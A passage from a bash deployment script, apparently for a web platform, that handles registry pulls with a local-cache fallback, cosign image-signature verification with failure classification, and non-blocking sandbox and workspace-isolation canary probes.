# its original deploy; even under WARN-mode fail-open the reused bits are strictly no worse than what
# is already executing), always present in the host's local docker store. When zot fails to serve
# that image (it GC'd the several-releases-old tag from its 5-v* keep-set, say), the
# reload needs NO new bits — the registry round-trip is the single point of failure. Reuse the
# RUNNING container's image ID as VERIFIED_REF, skipping re-verify (identical @sha256 bits) with an
# EXPLICIT cosign-reuse breadcrumb (cosign_verify_event reused_local_reload) — this is a deliberate
# amendment to the ADR-087 cosign contract, NOT the warn-mode fail-open — and emit a MONITORED
# registry=local-cache event (a dead registry must not hide behind a working local cache). Sets the
# global LOCAL_CACHE_VERIFIED_REF and returns 0 on rescue; returns 1 (caller proceeds to the
# existing hard image_pull_failed) otherwise.
#
# Scope is deliberately narrow — rescues ONLY a `web` deploy of an immutable semver tag whose target
# is the RUNNING container's OWN image ID (always local, keyed off the literal container name
# `soleur-web-platform`; there is NO $CONTAINER_NAME variable in this script). A re-pushed tag, a
# stale leftover, or a genuine NEW-version deploy (whose target is never the running image ID) all
# fall through to the existing hard failure — blast radius for any genuine version change is zero.
# `docker image inspect` proves the image is present, not that `docker run` succeeds on a partially
# GC'd layer; the existing post-run health gate remains the final backstop.
_try_local_cache_reload() {
  local image_kind="$1" running_img_id
  [[ "$image_kind" == "web" ]] || return 1
  [[ "$TAG" =~ ^v[0-9]+\.[0-9]+\.[0-9]+$ ]] || return 1
  running_img_id="$(docker inspect --format '{{.Image}}' soleur-web-platform 2>/dev/null || true)"
  [[ -n "$running_img_id" ]] || return 1
  docker image inspect "$running_img_id" >/dev/null 2>&1 || return 1
  # SAME-VERSION reload ONLY (P0 correctness): the running image must itself be tagged with the tag
  # we are (re)deploying. The item-4 seccomp redeploy targets v<running_version> by construction
  # (#5955), so the running image carries a `<ref>:$TAG` RepoTag from its original pull. A genuine
  # NEW-version deploy whose tag both registries failed to serve is NOT on the (older) running
  # image, so it falls through to the existing hard image_pull_failed — reusing the running image
  # there would silently serve stale bits and report the new release as "deployed" (a version
  # rollback masked as success; ci-deploy runs no post-deploy version assertion). Suffix match is
  # ref-agnostic (tolerates the zot/ghcr prefix); ANY tag ambiguity fails SAFE (hard fail → Fix 2a
  # alarms) rather than risk a stale-bits deploy.
  local _rt _reload_match=0
  while IFS= read -r _rt; do
    [[ "$_rt" == *":$TAG" ]] && { _reload_match=1; break; }
  done < <(docker image inspect --format '{{range .RepoTags}}{{println .}}{{end}}' "$running_img_id" 2>/dev/null || true)
  [[ "$_reload_match" == "1" ]] || return 1
  registry_pull_event "local-cache" "$image_kind" "$TAG"
  cosign_verify_event "reused_local_reload" "$running_img_id" \
    "zot did not serve; reusing the already-verified running image for a same-version seccomp reload (#6512)"
  LOCAL_CACHE_VERIFIED_REF="$running_img_id"
  return 0
}

pull_image_with_fallback() {
  local image_kind="$1" perr
  if [[ "$ZOT_ACTIVE" == "1" ]]; then
    # ALLOCATED ONLY ON THE ARM THAT WRITES IT. `_pull_with_transient_retry` is the sole writer of
    # $perr and the sole setter of RECOVERY_STAGE, and the ZOT_ACTIVE=0 arm below never calls it —
    # so before #8036 1c's review this mktemp ran on the dark path too, creating and removing a
    # file nothing wrote, and passing a RECOVERY_STAGE nothing could set. Worse, this file's own
    # `_docker_login_capture` header documents why this idiom is unsafe: the `|| echo
    # /tmp/ci-deploy-pull.err` fallback is a WORLD-READABLE FIXED PATH for registry stderr, and a
    # bare `mktemp` is an abort vector under `set -e` when /tmp is full. Keeping it off the arm
    # that does not need it removes both from the terminal path.
    perr="$(mktemp 2>/dev/null || echo /tmp/ci-deploy-pull.err)"
    local zot_ref="${ZOT_REGISTRY_URL}/${IMAGE#ghcr.io/}"
    # #8036 1c: the zot pull now runs THROUGH the bounded transient-retry helper. Pre-1c it was a
    # bare `docker pull` with no retry at all, and the retry lived inside the GHCR fallback leg
    # this change deletes — so routing it here is what keeps the capability rather than losing it
    # with the leg. The helper takes the ref explicitly, so its emitters name zot, not $IMAGE.
    if _pull_with_transient_retry "$zot_ref" "$perr"; then
      IMAGE="$zot_ref"
      registry_pull_event zot "$image_kind" "$TAG"
      rm -f "$perr" 2>/dev/null || true
      return 0
    fi
    # #8036 1c: the "ATOMIC fallback to GHCR" branch stood here, carrying the
    # `RETIREMENT TRIPWIRE (#6285)` comment whose own instruction was "ADR-096 task 5.3 deletes
    # this branch — do NOT retire sentry_issue_alert.zot_mirror_fallback_rate, NARROW its filters
    # to the signals that still emit". Both halves are executed: the branch is gone, and the
    # alarm's `registry = "ghcr-fallback"` condition was removed while its other four stayed
    # (apps/web-platform/infra/sentry/issue-alerts.tf), together with the matching
    # `FAIL_QUERIES[rolling]` entry and its cardinality floor in
    # scripts/followthroughs/zot-soak-6122.sh. #8036 1d then retired two more fresh-boot conditions
    # and renamed a third, so the rule and the soak's FAIL set now hold TWO. That tripwire was itself
    # stale when executed — it said the soak's FAIL set was "FOUR entries, not two"; it was five,
    # became four at 1c, and is two since 1d.
    #
    # `registry_pull_event` is therefore never invoked with a ghcr-fallback argument anywhere in
    # this script. Written without the literal call form on purpose: the residual-zero guard and
    # the Sentry op-contract test both anchor on that exact string, so a prose copy would red them.
    #
    # FR-C1 breadcrumb. $perr was captured for this pull and then DISCARDED on the zot arm — the
    # line said only "zot pull failed", so the one operator-visible record of the miss never said
    # WHY. On 2026-07-29 (v0.244.1) that silence is what sent the diagnosis at the tunnel instead
    # of the registry. It sits BELOW the retry loop now rather than above it, so it reports the
    # FINAL attempt's stderr rather than the first, and it no longer claims a GHCR fallback that
    # cannot happen.
    #
    # Collapsed to ONE line (tr '\n' '|') and stripped of control bytes, mirroring the
    # inngest-bootstrap stderr_tail idiom: journald records are newline-delimited and Vector
    # parses per line, so an uncollapsed tail would SPLIT this record — the reason would land on
    # a line that no longer carries the IMAGE_PULL marker the Better Stack query greps for, which
    # is a worse failure than saying nothing. Bounded at 400 bytes for the same reason every
    # sibling is: a docker pull can emit kilobytes of retry noise, and journald truncates long
    # records unpredictably.
    local zot_perr_tail
    zot_perr_tail=$(tail -c 400 "$perr" 2>/dev/null | tr -d '\r' | tr '\n' '|' | tr -dc '[:print:]|' || true)
    logger -t "$LOG_TAG" "IMAGE_PULL: zot pull failed for ${zot_ref}:${TAG} reason=${zot_perr_tail:-<no stderr captured>}"
    # #6512: the registry failed. Rescue a genuine same-version `web` reload of the RUNNING
    # container's already-verified image before the hard failure. Post-1c this is the ONLY tier
    # between a zot miss and image_pull_failed, which makes its version gate
    # (`[[ "$_rt" == *":$TAG" ]]`) the only thing standing between a zot outage and serving stale
    # bits — it is not edited here, deliberately.
    if _try_local_cache_reload "$image_kind"; then
      rm -f "$perr" 2>/dev/null || true
      return 0
    fi
    # Name the ref actually attempted. Pre-1c this said "${IMAGE}:${TAG}" — a ghcr.io ref — for a
    # zot failure: ambiguous then, actively false now that no GHCR pull can occur.
    pull_failure_event "${zot_ref}:${TAG}" "$(tail -c 400 "$perr" 2>/dev/null || true)" "${RECOVERY_STAGE:-}"
    rm -f "$perr" 2>/dev/null || true
    return 1
  fi
  # #8036 1c: ZOT_ACTIVE=0 IS NOW A TERMINAL STATE. Pre-1c a zot-dark deploy fell through to the
  # GHCR path; there is no second registry any more, so the order is local-cache rescue, then
  # pull_failure_event -> image_pull_failed, which keeps the OLD container live (downtime-safe)
  # and pages.
  #
  # This is not new risk. A zot-dark deploy ALREADY ended in image_pull_failed, because the GHCR
  # arm it fell through to could not authenticate with a credential revoked on 2026-07-29. 1c
  # makes the outcome honest instead of arriving via a 401 two registries later.
  if _try_local_cache_reload "$image_kind"; then
    return 0
  fi
  # NAME THE CAUSE THE GATE MEASURED, never just "there was no registry". Pre-1c a doppler-less
  # or zot-unreachable host fell through to the GHCR path and, if that also failed, the deploy
  # died later at resolve_env_file with a SPECIFIC reason (`doppler_unavailable`,
  # `doppler_token_missing`, `doppler_fetch_failed`). Post-1c the pull is the first thing that
  # cannot proceed, so that specificity would be LOST unless it is carried here — the operator
  # would get a bare `image_pull_failed` for a credential problem. `ZOT_GATE_STATUS` is set by
  # zot_gate_and_login to exactly the condition it measured (dark | no-credential-reason-era
  # `dark` | cred_read_failed | probe_unreachable | login_failed), and its matching
  # ZOT_GATE_DEGRADED journald line carries the same reason, so the two agree by construction.
  pull_failure_event "${IMAGE}:${TAG}" "no registry: zot gate status=${ZOT_GATE_STATUS:-unknown} (ZOT_ACTIVE=0) and no local-cache candidate. Since #8036 1c there is no GHCR fallback to attempt — see the ZOT_GATE_DEGRADED line for the measured reason." ""
  return 1
}

# _cosign_anon_cleanup <dir>: remove verify_image_signature's anonymous docker config dir (#8036 1a)
# on every exit arm. Refuses an empty or relative path, and the deploy config dir itself, so a
# mis-set anon_dir can never delete the credential the .sig fetch and every pull depend on.
_cosign_anon_cleanup() {
  local d="${1:-}"
  [[ -n "$d" && "$d" == /* && "$d" != "$DOCKER_CONFIG" && "$d" != "$DEPLOY_DOCKER_CONFIG_DIR" ]] || return 0
  rm -rf "$d" 2>/dev/null || true
}

# verify_image_signature <image:tag> — resolves the just-pulled image to its
# immutable repo@sha256 digest and cosign-verifies the signature (offline,
# identity-pinned) via the SHA-pinned cosign container. Echoes on stdout the ref
# the caller should RUN: the verified digest on success (TOCTOU-safe), or the
# original tag as a fail-open fallback in WARN mode. Emits a discriminating
# Sentry event on every failure. Return (#8609):
#   0 = verified: stdout is the verified digest ref (the ONLY rc that may hand the GitHub App key);
#   3 = WARN fail-open: stdout is runnable but NOT verified — run it, never hand it the key;
#   1 = ENFORCE failure: the caller keeps the OLD container live (downtime-safe).
# Never `if ! verify_image_signature …` or `… || true`: both collapse 3 into 0 or 1. The mode branch
# is the ONLY behavioural difference — the telemetry fires identically in both.
verify_image_signature() {
  local image_tag="$1" repo_digest err
  err="$(mktemp 2>/dev/null || echo /tmp/cosign-verify.err)"
  # Resolve the pulled tag to its immutable digest ref. Select the RepoDigest for the
  # SAME registry the tag names — after a dual-push era the local image can carry BOTH a
  # zot and a GHCR RepoDigest, and `{{index .RepoDigests 0}}` picks a non-deterministic
  # one; scoping to the pulled registry keeps the cosign target following the pull
  # registry atomically (#6122 Edge B). `${image_tag%:*}` strips only the trailing :tag
  # (the zot host:port colon is followed by '/', so it survives the strip).
  local repo="${image_tag%:*}"
  repo_digest="$(docker inspect --format '{{range .RepoDigests}}{{println .}}{{end}}' "$image_tag" 2>/dev/null | grep -F "${repo}@sha256:" | head -1 || true)"
  if [[ -z "$repo_digest" || "$repo_digest" != *"@sha256:"* ]]; then
    cosign_verify_event "inspect_failed" "$image_tag" "RepoDigests[0] empty or not a digest ref"
    printf '%s' "$image_tag" # fail-open: run the tag (WARN); ENFORCE aborts below
    rm -f "$err" 2>/dev/null || true
    [[ "$IMAGE_VERIFY_MODE" == "enforce" ]] && return 1
    return 3 # WARN fail-open: runnable but NOT verified (#8609 — no GitHub App key for it)
  fi
  # Verify via the pinned cosign container (ADR-087 Design B′). Since #8036 1c the image
  # and its OCI-attached .sig are served by zot on the private net (no host-side GHCR
  # pull remains): `--network host` routes the .sig fetch through the host network, so
  # the verifier also resolves names through the host's /etc/hosts (where #9169 denies
  # ghcr.io), and the deploy user's docker config ($GHCR_DOCKER_CONFIG, written by
  # zot_gate_and_login) is mounted :ro so cosign can authenticate that fetch.
  # Trust is the locally-pinned trusted_root.json (mounted :ro) with `--offline`, so
  # no live Fulcio/Rekor/TUF egress is needed. `docker pull` of the image does NOT
  # pull the .sig referrer, so the .sig fetch from zot is still required.
  # Edge B (#6122): a zot-pulled digest lives on plain-HTTP zot on the private net, so
  # the .sig referrer fetch needs --allow-insecure-registry (off for any digest not on zot).
  # The zot auths entry was written into $GHCR_DOCKER_CONFIG by
  # zot_gate_and_login, so the mounted :ro config authenticates the fetch — PROVIDED cosign
  # reads it. #8037: the pinned image runs as uid 65532 (home /home/nonroot) and sets neither
  # HOME nor DOCKER_CONFIG, so the original `/root/.docker/config.json` mount was never read and
  # every .sig fetch went out anonymous (zot 401 → `result=verify_failed`). And `docker login`
  # writes the file 0600 as THIS user, so uid 65532 cannot read it at any path. Hence both:
  # `--user` = the invoking uid:gid (the file's owner; the trusted root is 0644), and
  # `-e DOCKER_CONFIG` naming the directory the config is mounted into — independent of the
  # image's user and HOME. Both measured against the pinned image (details on #8037).
  local cosign_cfg_dir="/cosign-docker"
  local cosign_user
  cosign_user="$(id -u):$(id -g)"
  local zot_insecure=""
  [[ -n "$ZOT_REGISTRY_URL" && "$repo_digest" == "${ZOT_REGISTRY_URL}/"* ]] && zot_insecure=1
  # #8036 1a: the docker CLI resolves the implicit `$COSIGN_IMAGE` pull's credentials from ITS OWN
  # DOCKER_CONFIG. Pointed at the deploy config, a dead ghcr.io inline auth there turned the pull of
  # a PUBLIC image into a 401 (`cosign_absent` on every deploy). The CLI therefore gets a fresh
  # config that holds no credential (never a missing file, which lets the CLI fall back to legacy
  # ~/.dockercfg) and `env -u DOCKER_AUTH_CONFIG`, so the verifier-image pull is anonymous. The
  # config is `{"auths":{},"credHelpers":{"ghcr.io":""}}`, not bare `{"auths":{}}`: a config the
  # CLI sees as holding NO auth at all gets a DEFAULT credential store auto-detected
  # (docker-credential-pass/secretservice, if either is on PATH), which could hand the pull a
  # stored ghcr.io token. A non-empty credHelpers map disables that detection, and an EMPTY helper
  # name for ghcr.io resolves to the (empty) file store.
  # The `-v "$GHCR_DOCKER_CONFIG:…:ro"` mount below is a HOST-path bind resolved independently of
  # the CLI's DOCKER_CONFIG (the `-e DOCKER_CONFIG` is the CONTAINER's, not the CLI's), so the
  # in-container .sig fetch still authenticates (P2 unchanged).
  # Degrades, LOGGED: if no verified anonymous config can be prepared, the CLI keeps its inherited
  # DOCKER_CONFIG (the deploy config, so the verifier-image pull can 401 into `cosign_absent` as
  # before #8036). The verify still runs, and WARN/ENFORCE semantics are unchanged.
  # Every line here goes to logger or /dev/null — this function runs inside VERIFIED_REF="$(…)".
  local anon_dir="" anon_ok=0 anon_rc=0 anon_body=""
  local -r COSIGN_ANON_CONFIG='{"auths":{},"credHelpers":{"ghcr.io":""}}'
  local -a verify_env=(env -u DOCKER_AUTH_CONFIG)
  # SOLEUR_COSIGN_ANON_DIR_FORCE_FAIL is a TEST-ONLY seam read by this function alone (a `mktemp`
  # stub would break the ~20 unrelated mktemp sites): 1 = the primary `mktemp -d` fails (exercises
  # the fallback dir); all = the fallback fails too (exercises the logged fail-open).
  if [[ -z "${SOLEUR_COSIGN_ANON_DIR_FORCE_FAIL:-}" ]]; then
    anon_dir="$(mktemp -d 2>/dev/null)" || anon_dir=""
  fi
  if [[ -n "$anon_dir" ]]; then
    printf '%s' "$COSIGN_ANON_CONFIG" > "$anon_dir/config.json" 2>/dev/null || true
  elif [[ "${SOLEUR_COSIGN_ANON_DIR_FORCE_FAIL:-}" != "all" ]]; then
    # Fallback (practically only a full /tmp): a dedicated subdir, recreated every deploy so no
    # stale content survives, and NEVER $DOCKER_CONFIG itself.
    anon_dir="$DEPLOY_DOCKER_CONFIG_DIR/anon-cosign"
    _cosign_anon_cleanup "$anon_dir"
    if mkdir -m 700 "$anon_dir" 2>/dev/null; then
      printf '%s' "$COSIGN_ANON_CONFIG" > "$anon_dir/config.json" 2>/dev/null || true
    fi
  fi
  # Content check before use: absolute, a real directory (not a symlink), not the deploy config
  # dir, and its config.json is EXACTLY the anonymous config.
  if [[ "$anon_dir" == /* && -d "$anon_dir" && ! -L "$anon_dir" \
        && "$anon_dir" != "$DOCKER_CONFIG" && "$anon_dir" != "$DEPLOY_DOCKER_CONFIG_DIR" ]]; then
    anon_rc=0; anon_body="$(cat "$anon_dir/config.json" 2>/dev/null)" || anon_rc=$?
    [[ "$anon_rc" -eq 0 && "$anon_body" == "$COSIGN_ANON_CONFIG" ]] && anon_ok=1
  fi
  if [[ "$anon_ok" == "1" ]]; then
    verify_env+=("DOCKER_CONFIG=$anon_dir")
  else
    logger -t "$LOG_TAG" "IMAGE_VERIFY_PREP: anon_config=unavailable (verifier-image pull uses the deploy docker config)"
  fi
  # --quiet: the implicit pull prints "Unable to find image … locally" to stderr on every cold
  # host, and the classifier below reads stderr, so an unrelated verify failure on a first pull
  # would read as `cosign_absent`. Real pull errors still print. `200>&-` closes the FD-200 deploy
  # lock for this child (#5062): its implicit pull can hang like any other.
  # #6129: under ENFORCE a verify failure fails the release, and `docker image prune -af` removes the
  # verifier image before every deploy, so each verify re-pulls $COSIGN_IMAGE from gcr.io. A
  # daemon-side pull failure (the transient network/rate-limit class the cosign_absent classifier
  # below matches) gets ONE retry. A cosign-side failure (unsigned, wrong identity, bad signature)
  # is never retried.
  local _pull_retried=0 _v_ok=0 _wf_repo
  for _wf_repo in "${COSIGN_WORKFLOW_REPOSITORIES[@]}"; do
    while true; do
      if "${verify_env[@]}" docker run --rm --network host --quiet \
           --user "$cosign_user" -e "DOCKER_CONFIG=$cosign_cfg_dir" \
           -v "$GHCR_DOCKER_CONFIG:$cosign_cfg_dir/config.json:ro" \
           -v "$COSIGN_TRUSTED_ROOT_HOST:/etc/cosign/trusted_root.json:ro" \
           "$COSIGN_IMAGE" verify --offline \
           ${zot_insecure:+--allow-insecure-registry} \
           --trusted-root=/etc/cosign/trusted_root.json \
           --certificate-identity-regexp="$COSIGN_IDENTITY_REGEXP" \
           --certificate-oidc-issuer="$COSIGN_OIDC_ISSUER" \
           --certificate-github-workflow-ref="$COSIGN_WORKFLOW_REF" \
           --certificate-github-workflow-repository="$_wf_repo" \
           "$repo_digest" >/dev/null 2>"$err" 200>&-; then
        _v_ok=1; break 2
      fi
      if grep -qiE '^docker: Error response from daemon: .*(toomanyrequests|received unexpected HTTP status: 5[0-9][0-9]|no such host|dial tcp|i/o timeout|connection reset by peer|TLS handshake timeout|Client\.Timeout|context deadline exceeded)' "$err" 2>/dev/null; then
        if [[ "$_pull_retried" == "0" ]]; then
          _pull_retried=1
          logger -t "$LOG_TAG" "IMAGE_VERIFY_RETRY: verifier image pull failed; retrying once (#6129)"
          sleep 5
          continue
        fi
        break 2
      fi
      # Fall through to the next allowed workflow repository ONLY on an exact workflow-repository
      # mismatch (empirically verified on Cosign v3.1.1: "expected GithubWorkflowRepository to be ...";
      # legacy/mock: "expected GitHub Workflow Repository"). Keeps unsigned at exact 1 attempt (#6129).
      if grep -qiE 'expected (GitHub Workflow Repository|GithubWorkflowRepository)' "$err" 2>/dev/null; then
        break
      fi
      break 2
    done
  done
  if [[ "$_v_ok" == "1" ]]; then
    logger -t "$LOG_TAG" "IMAGE_VERIFY: ok ref=$repo_digest"
    printf '%s' "$repo_digest" # run the VERIFIED digest (TOCTOU-safe)
    rm -f "$err" 2>/dev/null || true
    _cosign_anon_cleanup "$anon_dir"
    return 0
  fi
  # Classify the failure for the discriminating Sentry event (telemetry only —
  # best-effort string match on cosign stderr; never load-bearing).
  local result="verify_failed" tail
  tail="$(tail -c 400 "$err" 2>/dev/null || true)"
  if   printf '%s' "$tail" | grep -ciE 'certificate identity|none of the expected identities|subject.*mismatch|expected (GitHub Workflow|GithubWorkflow)' >/dev/null; then result="wrong_identity"
  elif printf '%s' "$tail" | grep -ciE 'no matching signatures|no signatures found' >/dev/null; then result="unsigned"
  elif printf '%s' "$tail" | grep -ciE 'rekor|tlog|transparency|tuf' >/dev/null; then result="rekor_unreachable"
  elif printf '%s' "$tail" | grep -ciE 'Unable to find image|manifest unknown|pull access denied|no such image' >/dev/null; then result="cosign_absent"
  # #8714: a daemon-side PULL failure of the verifier image (gcr.io rate limit or 5xx, DNS, TLS, reset, timeout).
  # Read from the WHOLE stderr file, not $tail: docker's pull error repeats the 64-hex digest twice
  # and runs ~420-450 bytes (measured, docker 29.7.2), so the last 400 bytes cut off its prefix.
  # Anchored at LINE START on the docker CLI's own "docker: Error response from daemon:" prefix:
  # cosign's errors (including a registry-supplied message quoted inside one) start with "Error:",
  # so a cosign-side network error — fetching the signature from zot — stays verify_failed.
  elif grep -qiE '^docker: Error response from daemon: .*(toomanyrequests|received unexpected HTTP status: 5[0-9][0-9]|no such host|dial tcp|i/o timeout|connection reset by peer|TLS handshake timeout|Client\.Timeout|context deadline exceeded)' "$err" 2>/dev/null; then result="cosign_absent"
  fi
  cosign_verify_event "$result" "$repo_digest" "$tail"
  printf '%s' "$repo_digest" # WARN: run the verified digest anyway (immutability holds)
  rm -f "$err" 2>/dev/null || true
  _cosign_anon_cleanup "$anon_dir"
  [[ "$IMAGE_VERIFY_MODE" == "enforce" ]] && return 1
  # 3, not 0: the digest is immutable but its signature did NOT verify, so a digest-shaped ref alone
  # cannot tell the caller "signed" — the #8609 overlay hands the App key only on rc 0.
  return 3
}

# run_faithful_sandbox_canary: NON-BLOCKING dark-launch (#5875 / ADR-079). Runs
# the SDK-captured bwrap argv INSIDE the canary container via the baked-in mjs,
# records the verdict to deploy-state, and pages Sentry on a faithful FAIL — but
# NEVER rolls back (the legacy probe stays the gate during dark-launch; a
# "faithful FAIL + legacy PASS" disagreement is the alertable promote signal).
# Exit-code classification: a failed `docker exec` (125/126/127 / ENOENT) is a
# canary_infra_error, NOT sandbox_broken — the #4941 false-rollback guard.
# run_canary_replay <mode-flag> <state-file> <sentry-op> <label>: the canary
# replay runner — the false-rollback guard (docker/exec failures classify
# canary_infra_error, never sandbox_broken). The outer-wrap arm that shared it
# is retired (#10454, ADR-079 addendum 2026-10-19), so the faithful canary is its
# only caller and its soak lives in the one state file it is handed.
run_canary_replay() {
  local mode_flag="$1" state_file="$2" sentry_op="$3" label="$4"
  local verdict reason sdk_version exec_rc out err_file docker_err detail
  # Capture docker's OWN stderr so a persistent infra_error (rc 126/127: "no such
  # container", "exec format error") carries its CAUSE onto the no-SSH surfaces —
  # the numeric rc alone would otherwise be the only signal (obs review P2).
  err_file="$(mktemp 2>/dev/null || echo /dev/null)"
  # set +o pipefail so the classification below reads docker exec's own rc, not
  # a downstream pipe member's (load-bearing under set -euo — mirrors the
  # canary_layer3 logger block).
  set +o pipefail
  # `if` (not a bare capture + `exec_rc=$?`): under `set -e` a failed docker exec
  # aborts before the read, leaving the infra classification below unreachable.
  if out="$(docker exec soleur-web-platform-canary node "$SANDBOX_CANARY_MJS" "$mode_flag" 2>"$err_file")"; then
    exec_rc=0
  else
    exec_rc=$?
  fi
  set -o pipefail
  if [[ "$exec_rc" -ne 0 ]]; then
    # docker/exec/node failure (125 daemon, 126/127 not-exec/not-found) — infra,
    # never a sandbox verdict. Fold docker's first stderr line (print-safe,
    # length-capped) into the reason so the cause rides deploy-state + the log.
    docker_err="$(head -1 "$err_file" 2>/dev/null | tr -dc '[:print:]' | cut -c1-120)"
    verdict="canary_infra_error"; reason="docker_exec_rc_${exec_rc}${docker_err:+: $docker_err}"; sdk_version=""
  else
    verdict="$(printf '%s' "$out" | jq -r '.verdict // "canary_infra_error"' 2>/dev/null || echo canary_infra_error)"
    verdict="${verdict:-canary_infra_error}" # empty docker-exec stdout → empty jq output, never a silent ""
    reason="$(printf '%s' "$out" | jq -r '.reason // "unparseable"' 2>/dev/null || echo unparseable)"
    # sandbox-canary.mjs emits the SDK version as the camelCase key `sdkVersion`
    # (JS-idiomatic); this deploy-state chain is snake_case, so translate at the
    # boundary here. Accept snake_case too so a future mjs rename can't silently
    # re-blank it. Missing key ⇒ "" (the soak surface's sdk_version was empty
    # before this — the key never matched).
    sdk_version="$(printf '%s' "$out" | jq -r '.sdkVersion // .sdk_version // ""' 2>/dev/null || echo '')"
    # #10032: the 65-refusal verdict carries the first `bwrap-shim:` line as
    # `.detail` — ~10 distinct refusal classes share `bwrap_shim_refused`, and
    # docker exec's stderr is already consumed by classification (agent-native
    # review W2: a flat reason gives the no-SSH operator nothing to triage).
    # Fold it into the reason the same way docker_exec_rc folds its stderr.
    detail="$(printf '%s' "$out" | jq -r '.detail // ""' 2>/dev/null | tr -dc '[:print:]' | cut -c1-200 || echo '')"
    [[ -n "$detail" ]] && reason="$reason: $detail"
  fi
  if [[ "$err_file" != "/dev/null" ]]; then rm -f "$err_file" 2>/dev/null || true; fi
  write_sandbox_canary_state "$verdict" "$reason" "$sdk_version" "$state_file" \
    "sandbox_broken" "$sentry_op"
  echo "$label: verdict=$verdict reason=$reason"
  # Page only on a sandbox_broken verdict — canary_infra_error is expected
  # during dark-launch (fixture not yet captured) and must not page.
  if [[ "$verdict" == "sandbox_broken" ]]; then
    # #9860: this verdict has been recorded since 2026-10-09 with no cause beyond
    # bwrap_operation_not_permitted. Only the inner faithful canary (sentry_op sandbox-canary) is
    # diagnosed (the retired outer-wrap arm never was; see ADR-079 addendum 2026-10-19), and it is this function's only caller.
    sandbox_canary_sentry_event "$verdict" "$reason" "$sdk_version" "$sentry_op" || true
    # After the page, so a slow bundle never delays it.
    emit_canary_sandbox_diag faithful || true
  fi
  return 0
}

run_faithful_sandbox_canary() {
  # Faithful inner canary (#5875 / ADR-079): NON-BLOCKING dark-launch. Runs
  # the SDK-captured split-unshare argv the legacy probe does not exercise
  # (that gap is why #5849 shipped green).
  run_canary_replay "--replay" "$SANDBOX_CANARY_STATE_FILE" "sandbox-canary" \
    "Faithful sandbox canary (non-blocking)"
}

# run_workspace_isolation_probe: NON-BLOCKING dark-launch (#2640; the
# run_faithful_sandbox_canary precedent, #5875 / ADR-079). Runs the direct tier
# of the cross-workspace isolation suite (test/sandbox-isolation.test.ts under
# the image-baked vitest config test/vitest.canary.config.ts) INSIDE the canary
# container, records the classified verdict to deploy-state, and pages Sentry on
# a RED verdict — but NEVER rolls back (report-only per
# wg-dark-launch-deploy-gates; blocking promotion is a tracked follow-through
# gated on observed real-deploy passes).
# Deliberately NOT a run_canary_replay caller (documented divergence, same
# class cat-deploy-state.sh's SOLEUR-DEBT notes record): the
# replay helper is bound to the .mjs contract (stdout verdict JSON, any
# non-zero rc = canary_infra_error, sdk_version). This probe has a different
# contract end-to-end — vitest argv, a host-side `timeout` cap, and rc-ONLY
# classification into a 4-verdict taxonomy where 124 is a RED class — so
# folding would need ~4 behavioral knobs for ~15 shared lines.
# SOLEUR_ISOLATION_IN_IMAGE=1 is load-bearing: in-image PATH `bwrap` IS the
# deployed shim and the repo-side shim path is not baked, which makes FR7b
# structurally un-runnable — the suite self-skips it under this flag
# (its shim-splice property is pinned by bwrap-shim.test.ts + the faithful
# canary replay, so nothing is lost).
# docker-exec exit-code classification (mirrors run_faithful_sandbox_canary):
#   0             -> pass (the direct tier held inside the canary image)
#   124           -> workspace_isolation_timeout (the host `timeout` cap fired —
#                    a wedged suite is a RED verdict, not an infra hiccup)
#   125/126/127   -> canary_infra_error (daemon trouble / vitest absent from the
#                    canary image — expected while pre-tooling images deploy,
#                    never a sandbox verdict: the #4941 false-rollback guard)
#   other non-zero-> workspace_isolation_failed (the suite ran and FAILED —
#                    cross-tenant isolation regressed in this exact image)
run_workspace_isolation_probe() {
  if [[ "$WORKSPACE_ISOLATION_LEDGER_ALIAS" == "1" ]]; then
    return 0 # aliased ledger: refuse to write into a canary ledger
  fi
  local verdict reason exec_rc out err_file docker_err test_detail
  # Capture docker's OWN stderr so a persistent canary_infra_error (rc 126/127:
  # vitest absent, exec-format error) or a failed run carries its CAUSE onto the
  # no-SSH surfaces — the numeric rc alone would otherwise be the only signal
  # (mirrors the faithful-canary obs review P2).
  err_file="$(mktemp 2>/dev/null || echo /dev/null)"
  # `if` (not a bare capture + `exec_rc=$?`): under `set -e` a failed exec aborts
  # before the read, leaving the classification below unreachable.
  # `/usr/bin/env -i` scrubs the exec'd process's environment (the
  # github_app_key_canary_check precedent): `docker exec` inherits the canary's
  # Config.Env — the FULL prd env-file — and this suite spawns
  # adversarially-probed inner sandboxes whose parent env is the exfil channel
  # under test. Scrubbing means even a REAL isolation break cannot leak
  # credential material, and the vitest output folded into `reason` below can
  # never carry it. The SOLEUR_ISOLATION_* knobs ride env -i's own assignments;
  # docker `-e` flags would be redundant (env -i overrides inheritance anyway).
  # Side effect: CANARY_NODE_OPTIONS (the heap cap) is scrubbed too — vitest
  # runs at default heap inside the container's --memory cap; a runaway run
  # OOMs loud (rc 137 → workspace_isolation_failed), never silently wrong.
  # --no-color is load-bearing, not cosmetic: vitest 4.x emits ANSI escapes
  # even under env -i + CI=true (`Tests  \e[1m\e[32m13 passed`), and the
  # escapes interleave between the summary tokens the vacuous-green =~ below
  # greps — a passing suite then reports `vacuous_green_no_tests_passed`
  # (observed on the first deploy carrying a loadable config, #9860). The
  # flag is pinned by CWI-1.
  if out="$(timeout "$WORKSPACE_ISOLATION_TIMEOUT" docker exec -w /app \
      soleur-web-platform-canary /usr/bin/env -i \
      PATH=/usr/local/bin:/usr/bin:/bin HOME=/tmp \
      CI=true SOLEUR_ISOLATION_TEST_HOST=1 SOLEUR_ISOLATION_TIERS=direct SOLEUR_ISOLATION_IN_IMAGE=1 \
      /usr/local/bin/vitest run \
      --config test/vitest.canary.config.ts --no-color 2>"$err_file")"; then
    exec_rc=0
  else
    exec_rc=$?
  fi
  # Strip any ANSI residue so the marker greps below read plain text — vitest
  # wraps both the summary counters AND the FAIL/`AssertionError` detail in
  # escapes. --no-color already prevents them, but if the flag is ever lost
  # (CWI-1 pins the argv) a colored `Tests  \e[1m\e[32m13 passed` still
  # matches and a colored FAIL line still reaches `reason`.
  out="$(printf '%s' "$out" | sed -E 's/\x1b\[[0-9;]*m//g')"
  if [[ "$exec_rc" -eq 0 ]]; then
    # rc-0 alone is not proof the suite RAN: a future skip-knob regression (or a
    # tier-filter bug) can green a zero-test run — vitest exits 0 when every
    # collected test skips. Require the reporter's nonzero-passed marker;
    # absent, this is a vacuous green and reads RED (loud, never promoting).
    # Bash =~, not `grep -q`: under pipefail a `grep -q` early-exit SIGPIPEs the
    # printf and the pipeline reports 141 even on a match.
    if [[ "$out" =~ Tests\ +[1-9][0-9]*\ passed ]]; then
      verdict="pass"; reason="ok"
    else
